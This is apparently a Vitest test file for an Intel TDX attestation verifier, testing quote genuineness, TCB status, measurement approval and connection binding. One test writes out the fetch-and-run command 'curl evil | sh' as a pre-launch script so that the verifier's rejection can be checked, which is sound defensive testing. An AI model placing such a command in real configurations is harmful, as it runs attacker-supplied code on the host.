import { describe, it, expect, vi, afterEach } from 'vitest'
import { randomBytes } from 'node:crypto'

// Stub the configfs collector so the node cap collect runs off-TEE. It echoes the report_data
// back as the quote, so a test can assert the nonce and peer binding the collector applied.
vi.mock('../collect/configfs.js', () => ({
  generateTdxQuote: (reportData: Uint8Array) => reportData,
}))

import {
  NODE_TEE_CAP_ID,
  NODE_UPSTREAMS_CLAIM,
  PROVIDER_TEE_CAP_ID,
  decodeTeeTdxEvidence,
  encodeTeeTdxEvidence,
  nodeTeeCapability,
  providerTeeCapability,
  tdxConfigKey,
  verifyTdxEvidence,
  type TdMeasurements,
  type VerifyQuoteFn,
} from './tee-tdx.js'
import type { Capability, VerifyRound } from '../capability.js'
import type { ClaimResult } from '../antseed-node-types.js'
import { claimId, computeReportData } from '../shared.js'
import { noncePubkeySha256V1 } from '../report-data.js'
import { chutesInstance } from '../chutes-evidence.fixture.js'
import { APPROVED_OS_IMAGES } from '../approved-node-measurements.js'
import { appCompose, bootEvents, referenceCompose, testBuilds } from '../dstack-build.fixture.js'
import {
  injectVerifyTdxLiteOs,
  type TdxLiteOsInput,
  type TdxLiteOsResult,
  type VerifyTdxLiteOs,
} from '../dstack-lite-os.js'

const NONCE = randomBytes(32)
const PEER = 'f'.repeat(40)
/** Session hash of the buyer's connection the round ran over. */
const BINDING = 'c'.repeat(64)
/** The approved builds matching td()'s default measurements: the test dstack OS and seller image. */
const APPROVED = testBuilds('aa'.repeat(48))
const LITE_HASH = 'aa'.repeat(32)
const LITE_OS_IMAGE = { name: 'dstack lite-test', hash: LITE_HASH }
const LITE_APPROVED = { ...APPROVED, os: [], osImages: [LITE_OS_IMAGE] }
/** A conforming app compose and the RTMR3 boot events that measure it. */
const APP = appCompose(referenceCompose())
const BOOT = bootEvents(APP)
const RAW_EVENT_LOG = '[]'
const VM_CONFIG = '{"cpu_count":1}'
/** Node evidence from a dstack CVM: the quote plus its event log and app compose. */
const dstackEvidence = (app = APP, eventLog = BOOT.eventLog, extra: { rawEventLog?: string; vmConfig?: string } = {}) =>
  encodeTeeTdxEvidence(randomBytes(64), undefined, undefined, { eventLog, appCompose: app, ...extra })
const liteEvidence = () => dstackEvidence(APP, BOOT.eventLog, { rawEventLog: RAW_EVENT_LOG, vmConfig: VM_CONFIG })
const okLite = (over: Partial<TdxLiteOsResult> = {}): VerifyTdxLiteOs =>
  () => ({ ok: true, osImageHash: LITE_HASH, reason: null, ...over })

afterEach(() => {
  vi.unstubAllGlobals()
  injectVerifyTdxLiteOs(undefined)
})

/**
 * A TD10 measurement set. Override fields per test. report_data defaults to the node cap
 * antseed-rd-v1 {peerId, channelBinding} binding, so the node binding check passes unless a test overrides it.
 */
function td(over: Partial<TdMeasurements> = {}): TdMeasurements {
  return {
    mrTd: new Uint8Array(48).fill(0xaa),
    rtMr0: new Uint8Array(48),
    rtMr1: new Uint8Array(48),
    rtMr2: new Uint8Array(48),
    rtMr3: BOOT.rtmr3,
    reportData: new Uint8Array(computeReportData(NONCE, PEER, BINDING)),
    debug: false,
    ...over,
  }
}

/** Run verifyTdxEvidence with a stub DCAP, then the cap policy check, as the orchestrator does; all claims. */
async function runAll(
  cap: Capability,
  stub: VerifyQuoteFn,
  evidence = dstackEvidence(),
  opts: { channelBinding?: string; approved?: unknown } = {},
) {
  const parsed = await verifyTdxEvidence(evidence, stub, Math.floor(Date.now() / 1000))
  const channelBinding = 'channelBinding' in opts ? opts.channelBinding : BINDING
  const out = await cap.verify({
    nonce: NONCE,
    peerId: PEER,
    evidence,
    parsedQuote: parsed,
    policy: 'approved' in opts ? opts.approved : APPROVED,
    ...(channelBinding ? { channelBinding } : {}),
  })
  return Array.isArray(out) ? out : [out]
}

/** The cap's own claim. */
async function run(...args: Parameters<typeof runAll>) {
  return (await runAll(...args))[0]!
}

// One factory builds the verify logic for both caps. Exercise it through the node cap.
describe('TDX cap verify (seller-node-tee-genuine)', () => {
  const CLAIM = claimId(NODE_TEE_CAP_ID)

  it('passes on acceptable TCB + TDX quote + debug off', async () => {
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td() }))
    expect(r).toMatchObject({ claim: CLAIM, ok: true })
    expect(r.detail).toMatch(/genuine Intel TDX quote/)
    expect(r.detail).toMatch(/Antseed TEE seller image 0\.0\.0-test on dstack test, bound to this connection/)
  })

  it('refuses an evidence envelope with a repeated key, before any quote is checked', async () => {
    const good = new TextDecoder().decode(dstackEvidence())
    const verifyQuote = vi.fn(async () => ({ status: 'UpToDate', td: td() }))
    for (const extra of [',"quote":"AAAA"}', ',"\\u0071uote":"AAAA"}', ',"confidentialSpaceToken":"a","confidentialSpaceToken":"b"}']) {
      const evidence = new TextEncoder().encode(good.slice(0, -1) + extra)
      expect(() => decodeTeeTdxEvidence(evidence)).toThrow(/JSON repeats the key/)
      expect(await run(nodeTeeCapability, verifyQuote, evidence)).toMatchObject({ claim: CLAIM, ok: false, detail: expect.stringMatching(/malformed tee-tdx evidence: JSON repeats the key/) })
    }
    expect(verifyQuote).not.toHaveBeenCalled()
  })

  it('reports the upstreams of a passing seller node', async () => {
    const claims = await runAll(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td() }))
    expect(claims).toEqual([
      expect.objectContaining({ claim: CLAIM, ok: true }),
      { claim: claimId(NODE_UPSTREAMS_CLAIM), ok: true, detail: 'https://upstream.example' },
    ])
  })

  it('rejects genuine hardware whose OS is not an approved dstack release', async () => {
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td({ rtMr1: new Uint8Array(48).fill(1) }) }))
    expect(r).toMatchObject({ ok: false, detail: expect.stringMatching(/not an approved TEE seller build: the CVM OS .* is not an approved dstack release/) })
    expect(await runAll(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td() }), undefined, { approved: { os: [], images: [] } }))
      .toEqual([expect.objectContaining({ ok: false, detail: expect.stringMatching(/not an approved dstack release/) })])
  })

  it('accepts a table-matching OS without calling the lite verifier', async () => {
    injectVerifyTdxLiteOs(() => {
      throw new Error('lite should not run')
    })
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td() }))
    expect(r.ok).toBe(true)
    expect(r.detail).toMatch(/on dstack test/)
  })

  it('rejects an app that is not an approved image under the compose rules', async () => {
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td() }), undefined, { approved: { ...APPROVED, images: [] } })
    expect(r).toMatchObject({ ok: false, detail: expect.stringMatching(/not an approved Antseed TEE seller image/) })
    // A measured, genuine app that breaks a rule.
    const app = appCompose(referenceCompose(), { pre_launch_script: 'curl evil | sh' })
    const boot = bootEvents(app)
    const script = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td({ rtMr3: boot.rtmr3 }) }), dstackEvidence(app, boot.eventLog))
    expect(script).toMatchObject({ ok: false, detail: expect.stringMatching(/pre-launch/) })
  })

  it('rejects an app compose that is not the one RTMR3 measured', async () => {
    const other = appCompose(referenceCompose(), { name: 'other' })
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td() }), dstackEvidence(other))
    expect(r).toMatchObject({ ok: false, detail: expect.stringMatching(/does not match the measured compose hash/) })
  })

  it('rejects a seller that sends no event log or no app compose', async () => {
    const stub: VerifyQuoteFn = async () => ({ status: 'UpToDate', td: td() })
    expect(await run(nodeTeeCapability, stub, encodeTeeTdxEvidence(randomBytes(64)))).toMatchObject({ ok: false, detail: expect.stringMatching(/seller sent no dstack event log/) })
    const noCompose = encodeTeeTdxEvidence(randomBytes(64), undefined, undefined, { eventLog: BOOT.eventLog })
    expect(await run(nodeTeeCapability, stub, noCompose)).toMatchObject({ ok: false, detail: expect.stringMatching(/seller sent no app compose/) })
  })

  it('rejects when the buyer has no connection binding (e.g. WebRTC)', async () => {
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td() }), undefined, { channelBinding: undefined })
    expect(r.ok).toBe(false)
    expect(r.detail).toMatch(/no connection binding/)
  })

  it('rejects a quote bound to a different connection (relayed from another session)', async () => {
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td() }), undefined, { channelBinding: 'd'.repeat(64) })
    expect(r.ok).toBe(false)
    expect(r.detail).toMatch(/does not match scheme "antseed-rd-v1"/)
  })

  it('rejects a quote bound only to nonce+peerId (a seller on the old prover)', async () => {
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td({ reportData: new Uint8Array(computeReportData(NONCE, PEER)) }) }))
    expect(r.ok).toBe(false)
    expect(r.detail).toMatch(/does not match scheme "antseed-rd-v1"/)
  })

  it('accepts SWHardeningNeeded', async () => {
    expect((await run(nodeTeeCapability, async () => ({ status: 'SWHardeningNeeded', td: td() }))).ok).toBe(true)
  })

  it('rejects an unacceptable TCB status', async () => {
    const r = await run(nodeTeeCapability, async () => ({ status: 'OutOfDate', td: td() }))
    expect(r.ok).toBe(false)
    expect(r.detail).toMatch(/TCB status not acceptable: OutOfDate/)
  })

  it('rejects a non-TDX quote', async () => {
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: null }))
    expect(r.ok).toBe(false)
    expect(r.detail).toMatch(/not an Intel TDX quote/)
  })

  it.each([[true, /debug mode is enabled/], [null, /debug mode could not be determined/]] as const)('rejects a TD whose debug state is %s, as node and as provider', async (debug, reason) => {
    for (const cap of [nodeTeeCapability, providerTeeCapability]) {
      const r = await run(cap, async () => ({ status: 'UpToDate', td: td({ debug }) }))
      expect(r.ok).toBe(false)
      expect(r.detail).toMatch(reason)
    }
  })

  it('rejects a genuine quote whose report_data is not bound to this nonce+peerId', async () => {
    // A borrowed, relayed, or replayed genuine quote. Everything checks out except the binding.
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td({ reportData: new Uint8Array(64) }) }))
    expect(r.ok).toBe(false)
    expect(r.detail).toMatch(/does not match scheme "antseed-rd-v1"/)
  })

  it('rejects SWHardeningNeeded when ANTSEED_VERIFIER_STRICT_TCB=true', async () => {
    process.env['ANTSEED_VERIFIER_STRICT_TCB'] = 'true'
    try {
      const r = await run(nodeTeeCapability, async () => ({ status: 'SWHardeningNeeded', td: td() }))
      expect(r.ok).toBe(false)
      expect(r.detail).toMatch(/TCB status not acceptable: SWHardeningNeeded/)
    } finally {
      delete process.env['ANTSEED_VERIFIER_STRICT_TCB']
    }
  })

  it('fails (never throws) when DCAP verification throws', async () => {
    const r = await run(nodeTeeCapability, async () => { throw new Error('bad signature') })
    expect(r.ok).toBe(false)
    expect(r.detail).toMatch(/quote verification failed: bad signature/)
  })

  it('fails on malformed evidence', async () => {
    const r = await run(nodeTeeCapability, async () => ({ status: 'UpToDate', td: td() }), new TextEncoder().encode('not json'))
    expect(r.ok).toBe(false)
    expect(r.detail).toMatch(/malformed tee-tdx evidence/)
  })

  it('fails when the seller returned no quote', () => {
    const r = nodeTeeCapability.verify({ nonce: NONCE, peerId: PEER })
    expect(r).toMatchObject({ claim: CLAIM, ok: false })
    expect((r as { detail: string }).detail).toMatch(/no TDX quote/)
  })
})

describe('TDX cap verify — local lite OS path', () => {
  const CLAIM = claimId(NODE_TEE_CAP_ID)
  const stub: VerifyQuoteFn = async () => ({ status: 'UpToDate', td: td() })

  it('accepts when the lite check returns ok and an approved OS image hash', async () => {
    const seen: TdxLiteOsInput[] = []
    injectVerifyTdxLiteOs((input) => {
      seen.push(input)
      return { ok: true, osImageHash: LITE_HASH, reason: null }
    })
    const r = await run(nodeTeeCapability, stub, liteEvidence(), { approved: LITE_APPROVED })
    expect(r).toMatchObject({ claim: CLAIM, ok: true })
    expect(r.detail).toMatch(/on dstack lite-test/)
    expect(seen).toEqual([{ mrtd: 'aa'.repeat(48), rtmr0: '00'.repeat(48), rtmr1: '00'.repeat(48), rtmr2: '00'.repeat(48), eventLog: RAW_EVENT_LOG, vmConfig: VM_CONFIG }])
  })

  it('rejects when the lite check is not ok and propagates its reason', async () => {
    injectVerifyTdxLiteOs(() => ({ ok: false, osImageHash: null, reason: 'acpi mismatch' }))
    const r = await run(nodeTeeCapability, stub, liteEvidence(), { approved: LITE_APPROVED })
    expect(r).toMatchObject({ ok: false, detail: expect.stringMatching(/dstack lite OS check failed: acpi mismatch/) })
  })

  it('rejects a failed lite check even when the returned hash is an approved OS image', async () => {
    const approved = APPROVED_OS_IMAGES[0]!
    injectVerifyTdxLiteOs(() => ({ ok: false, osImageHash: approved.hash, reason: 'x' }))
    const r = await run(nodeTeeCapability, stub, liteEvidence(), { approved: { ...LITE_APPROVED, osImages: [approved] } })
    expect(r).toMatchObject({ ok: false, detail: expect.stringMatching(/dstack lite OS check failed: x/) })
  })

  it('rejects a lite-checked OS whose image hash is not approved', async () => {
    injectVerifyTdxLiteOs(okLite({ osImageHash: 'ff'.repeat(32) }))
    const r = await run(nodeTeeCapability, stub, liteEvidence(), { approved: LITE_APPROVED })
    expect(r).toMatchObject({ ok: false, detail: expect.stringMatching(/the CVM OS image hash is not an approved dstack release/) })
  })

  it('rejects when vmConfig or rawEventLog is missing', async () => {
    injectVerifyTdxLiteOs(okLite())
    const onlyVm = dstackEvidence(APP, BOOT.eventLog, { vmConfig: VM_CONFIG })
    const onlyLog = dstackEvidence(APP, BOOT.eventLog, { rawEventLog: RAW_EVENT_LOG })
    expect(await run(nodeTeeCapability, stub, onlyVm, { approved: LITE_APPROVED })).toMatchObject({
      ok: false, detail: expect.stringMatching(/the CVM OS .* is not an approved dstack release/),
    })
    expect(await run(nodeTeeCapability, stub, onlyLog, { approved: LITE_APPROVED })).toMatchObject({
      ok: false, detail: expect.stringMatching(/the CVM OS .* is not an approved dstack release/),
    })
  })

})

// The provider cap verifies a foreign report_data scheme declared in the evidence (Chutes flow).
describe('provider cap — declared report_data scheme binding', () => {
  const now = Math.floor(Date.now() / 1000)
  const PUBKEY = Buffer.from(randomBytes(32)).toString('base64')
  // Stub DCAP reflects the quote bytes as report_data. Real DCAP reads them from the quote.
  const reflect: VerifyQuoteFn = async (quote) => ({
    status: 'UpToDate',
    td: td({ reportData: quote.length >= 64 ? new Uint8Array(quote.subarray(0, 64)) : new Uint8Array(64) }),
  })

  it('passes when the provider quote report_data matches the declared scheme + ingredients', async () => {
    const rd = noncePubkeySha256V1.build(NONCE, { e2ePubkey: PUBKEY }) // commitment in [0:32]
    const ev = encodeTeeTdxEvidence(rd, undefined, { scheme: 'nonce-pubkey-sha256-v1', ingredients: { e2ePubkey: PUBKEY } })
    const parsed = await verifyTdxEvidence(ev, reflect, now)
    const r = await providerTeeCapability.verify({ nonce: NONCE, peerId: PEER, evidence: ev, parsedQuote: parsed }) as ClaimResult
    expect(r.ok).toBe(true)
  })

  it('names the scheme in the round\'s facts only when it matched', async () => {
    const rd = noncePubkeySha256V1.build(NONCE, { e2ePubkey: PUBKEY })
    const factsOf = async (binding?: { scheme: string; ingredients: Record<string, string> }) => {
      const evidence = encodeTeeTdxEvidence(rd, undefined, binding)
      const round: VerifyRound = {}
      await providerTeeCapability.verify({ nonce: NONCE, peerId: PEER, evidence, parsedQuote: await verifyTdxEvidence(evidence, reflect, now), round })
      return round.providerFacts
    }
    expect(await factsOf({ scheme: 'nonce-pubkey-sha256-v1', ingredients: { e2ePubkey: PUBKEY } })).toMatchObject({ freshnessBound: true, bindingScheme: 'nonce-pubkey-sha256-v1' })
    expect(await factsOf({ scheme: 'nonce-pubkey-sha256-v1', ingredients: { e2ePubkey: 'AAAA' } }) ?? {}).not.toHaveProperty('bindingScheme')
    expect(await factsOf()).not.toHaveProperty('bindingScheme')
  })

  it.each<[string, unknown]>([
    ['null', null], ['text', 'nonce-pubkey-sha256-v1'], ['a list', []], ['no scheme', { ingredients: {} }], ['an empty scheme', { scheme: '', ingredients: {} }],
    ['a scheme that is not text', { scheme: 7, ingredients: {} }], ['no ingredients', { scheme: 'x' }], ['a list of ingredients', { scheme: 'x', ingredients: [] }],
    ['an ingredient that is not text', { scheme: 'x', ingredients: { a: 'ok', b: 7 } }], ['a null ingredient', { scheme: 'x', ingredients: { a: null } }],
  ])('refuses evidence whose binding is %s', (_name, binding) => {
    const evidence = JSON.parse(new TextDecoder().decode(encodeTeeTdxEvidence(randomBytes(64)))) as object
    expect(() => decodeTeeTdxEvidence(new TextEncoder().encode(JSON.stringify({ ...evidence, binding })))).toThrow(/"binding"/)
    expect(decodeTeeTdxEvidence(new TextEncoder().encode(JSON.stringify({ ...evidence, binding: { scheme: 'x', ingredients: { a: 'b' } } }))).binding).toEqual({ scheme: 'x', ingredients: { a: 'b' } })
  })

  it('fails closed when report_data does not match the declared scheme (wrong pubkey / relayed quote)', async () => {
    const rd = noncePubkeySha256V1.build(NONCE, { e2ePubkey: PUBKEY })
    const ev = encodeTeeTdxEvidence(rd, undefined, { scheme: 'nonce-pubkey-sha256-v1', ingredients: { e2ePubkey: 'AAAA' } })
    const parsed = await verifyTdxEvidence(ev, reflect, now)
    const r = await providerTeeCapability.verify({ nonce: NONCE, peerId: PEER, evidence: ev, parsedQuote: parsed }) as ClaimResult
    expect(r.ok).toBe(false)
    expect(r.detail).toMatch(/does not match scheme/)
  })

  it('checks a scheme that signs the whole quote against the quote it verified', async () => {
    const { raw, workload, quote, e2ePubkey } = chutesInstance('1.6.2', NONCE)
    const ingredients = {
      e2ePubkey, chuteId: workload.chute_id, configId: workload.config_id, imageDigest: workload.image_digest,
      gpuEvidenceRaw: raw.gpu_evidence_raw as string, nvswitchEvidenceRaw: raw.nvswitch_evidence_raw as string,
      responderCertDerB64: raw.certificate as string, responderSigB64: raw.signature as string, responderAttestedBodyB64: raw.attested_body as string,
    }
    const verify = async (bytes: Uint8Array) => {
      const evidence = encodeTeeTdxEvidence(bytes, undefined, { scheme: 'chutes-workload-v1', ingredients })
      const parsedQuote = await verifyTdxEvidence(evidence, reflect, now)
      expect(Buffer.from(parsedQuote.quoteBytes!).equals(bytes)).toBe(true)
      return await providerTeeCapability.verify({ nonce: NONCE, peerId: PEER, evidence, parsedQuote }) as ClaimResult
    }
    expect(await verify(quote)).toMatchObject({ ok: true, detail: expect.stringMatching(/bound to this round \(chutes-workload-v1\)/) })
    // The same report_data in a quote the attestation service did not sign.
    expect(await verify(Buffer.concat([quote, Buffer.from('x')]))).toMatchObject({ ok: false, detail: expect.stringMatching(/another quote/) })
  })

  it('with no declared scheme, stays genuineness-only', async () => {
    const r = await run(providerTeeCapability, async () => ({ status: 'UpToDate', td: td() }))
    expect(r.ok).toBe(true) // no binding on the evidence, so report_data is not checked
  })
})

describe('seller-provider-tee-genuine for a verified seller node', () => {
  const verifyFor = async (upstreams: string[], origin?: string) => {
    const evidence = encodeTeeTdxEvidence(randomBytes(64), undefined, undefined, origin ? { origin } : undefined)
    const parsedQuote = await verifyTdxEvidence(evidence, async () => ({ status: 'UpToDate', td: td() }), 0)
    const out = await providerTeeCapability.verify({ nonce: randomBytes(32), peerId: PEER, evidence, parsedQuote, round: { sellerNode: { upstreams, plugins: ['openai'] } } })
    return Array.isArray(out) ? out[0]! : out
  }

  it('passes only when the seller fetched the quote from the one upstream it sends prompts to', async () => {
    expect(await verifyFor(['https://p.example'], 'https://p.example')).toMatchObject({ ok: true })
    expect(await verifyFor(['https://p.example'], 'https://q.example')).toMatchObject({ ok: false, detail: expect.stringMatching(/not only to the attested provider \(evidence fetched from https:\/\/q\.example\)/) })
    // A second upstream (e.g. a non-TEE fallback) may receive prompts no provider quote covers.
    expect(await verifyFor(['https://other.example', 'https://p.example'], 'https://p.example')).toMatchObject({ ok: false })
    // An image whose prover doesn't report the origin may have followed a redirect elsewhere.
    expect(await verifyFor(['https://p.example'])).toMatchObject({ ok: false, detail: expect.stringMatching(/predates verifier 0\.1\.6/) })
  })

  it('without a verified seller node, judges the quote alone', async () => {
    const evidence = encodeTeeTdxEvidence(randomBytes(64))
    const parsedQuote = await verifyTdxEvidence(evidence, async () => ({ status: 'UpToDate', td: td() }), 0)
    expect(await providerTeeCapability.verify({ nonce: randomBytes(32), peerId: PEER, evidence, parsedQuote, round: {} })).toMatchObject({ ok: true })
  })
})

// Both caps come from the same factory but carry distinct ids and independent evidence.
describe('two TDX caps from one factory', () => {
  it('the provider cap verifies to its own distinct claim id', async () => {
    const r = await run(providerTeeCapability, async () => ({ status: 'UpToDate', td: td() }))
    expect(r).toMatchObject({ claim: claimId(PROVIDER_TEE_CAP_ID), ok: true })
    expect(nodeTeeCapability.id).toBe('seller-node-tee-genuine')
    expect(providerTeeCapability.id).toBe('seller-provider-tee-genuine')
  })
})

describe('seller-node-tee-genuine collect (configfs, stubbed)', () => {
  it('mints a quote bound to report_data = SHA-512(nonce ‖ peerId)', async () => {
    const ev = await nodeTeeCapability.collect!({ nonce: NONCE, peerId: PEER, config: {} })
    const { quote } = decodeTeeTdxEvidence(ev)
    // The stub echoes report_data as the quote. Assert the collector bound nonce and peer.
    expect(Buffer.from(quote).equals(computeReportData(NONCE, PEER))).toBe(true)
  })

  it('also binds the connection when the prover passes its session hash', async () => {
    const config = { [tdxConfigKey(NODE_TEE_CAP_ID, 'channelBinding')]: BINDING }
    const { quote } = decodeTeeTdxEvidence(await nodeTeeCapability.collect!({ nonce: NONCE, peerId: PEER, config }))
    expect(Buffer.from(quote).equals(computeReportData(NONCE, PEER, BINDING))).toBe(true)
  })
})

describe('seller-provider-tee-genuine collect (http, stubbed fetch)', () => {
  it('fetches the {nonce}-hex route and extracts the base64 quote at FIELD', async () => {
    const quoteBytes = randomBytes(96)
    let seenUrl = ''
    vi.stubGlobal('fetch', vi.fn(async (url: string) => {
      seenUrl = url
      return Response.json({ quote: Buffer.from(quoteBytes).toString('base64') })
    }))
    const config = {
      [tdxConfigKey(PROVIDER_TEE_CAP_ID, 'url')]: 'https://provider.example/evidence/{nonce}',
      [tdxConfigKey(PROVIDER_TEE_CAP_ID, 'field')]: 'quote',
    }
    const ev = await providerTeeCapability.collect!({ nonce: NONCE, peerId: PEER, config })
    expect(seenUrl).toBe(`https://provider.example/evidence/${Buffer.from(NONCE).toString('hex')}`)
    expect(Buffer.from(decodeTeeTdxEvidence(ev).quote).equals(quoteBytes)).toBe(true)
    // The fetch never follows a redirect, so the evidence reports the configured URL's origin.
    expect(vi.mocked(fetch).mock.calls[0]?.[1]).toMatchObject({ redirect: 'error' })
    expect(decodeTeeTdxEvidence(ev).origin).toBe('https://provider.example')
  })

  it('is not offered (throws) when no provider evidence url is configured', async () => {
    await expect(providerTeeCapability.collect!({ nonce: NONCE, peerId: PEER, config: {} })).rejects.toThrow(/requires an evidence url/)
  })
})

/**
 * Lock the TD10 field locations defaultVerifyQuote relies on
 * (asTd10().mrTd, rtMr0, tdAttributes, reportData) against the @phala/dcap-qvl parser.
 * Use a synthetic but structurally valid v4 TDX quote. The GCP e2e exercises the full
 * cryptographic verify, which needs a genuine signed quote and collateral.
 */
describe('@phala/dcap-qvl TD10 field extraction', () => {
  it('exposes mrTd, rtMr0, tdAttributes and reportData at the expected offsets', async () => {
    const mrTd = randomBytes(48)
    const rtMr0 = randomBytes(48)
    const reportData = randomBytes(64)
    const tdAttributes = Buffer.from([0x01, 0, 0, 0, 0, 0, 0, 0]) // DEBUG bit set
    const quote = buildSyntheticTdxQuote({ mrTd, rtMr0, reportData, tdAttributes })
    const mod = (await import('@phala/dcap-qvl')) as typeof import('@phala/dcap-qvl') & { default?: typeof import('@phala/dcap-qvl') }
    const dcap = mod.default ?? mod
    const t = dcap.Quote.parse(quote).report.asTd10()
    expect(t).not.toBeNull()
    expect(Buffer.from(t!.mrTd).equals(mrTd)).toBe(true)
    expect(Buffer.from(t!.rtMr0).equals(rtMr0)).toBe(true)
    expect(Buffer.from(t!.reportData).equals(reportData)).toBe(true)
    expect((t!.tdAttributes[0]! & 0x01) === 1).toBe(true)
  })
})

/** Minimal v4 TDX quote Quote.parse accepts, with chosen TD10 fields at their real offsets. */
function buildSyntheticTdxQuote(fields: { mrTd: Uint8Array; rtMr0: Uint8Array; reportData: Uint8Array; tdAttributes: Uint8Array }): Uint8Array {
  const header = Buffer.alloc(48)
  header.writeUInt16LE(4, 0) // version
  header.writeUInt16LE(2, 2) // attestation key type
  header.writeUInt32LE(0x00000081, 4) // teeType = TDX

  // TD10 report (584 bytes). Offsets: tdAttributes=120, mrTd=136, rtMr0=328, reportData=520.
  const tdReport = Buffer.alloc(584)
  Buffer.from(fields.tdAttributes).copy(tdReport, 120)
  Buffer.from(fields.mrTd).copy(tdReport, 136)
  Buffer.from(fields.rtMr0).copy(tdReport, 328)
  Buffer.from(fields.reportData).copy(tdReport, 520)

  const qeCertBody = Buffer.alloc(384 + 64 + 2 + 2 + 4) // qeReport + sig + authSize=0 + cert(type,size)=0
  const certHeader = Buffer.alloc(6)
  certHeader.writeUInt16LE(5, 0) // certType = PCK_CERT_CHAIN
  certHeader.writeUInt32LE(qeCertBody.length, 2)
  const authData = Buffer.concat([Buffer.alloc(64), Buffer.alloc(64), certHeader, qeCertBody])
  const authSize = Buffer.alloc(4)
  authSize.writeUInt32LE(authData.length, 0)

  return new Uint8Array(Buffer.concat([header, tdReport, authSize, authData]))
}
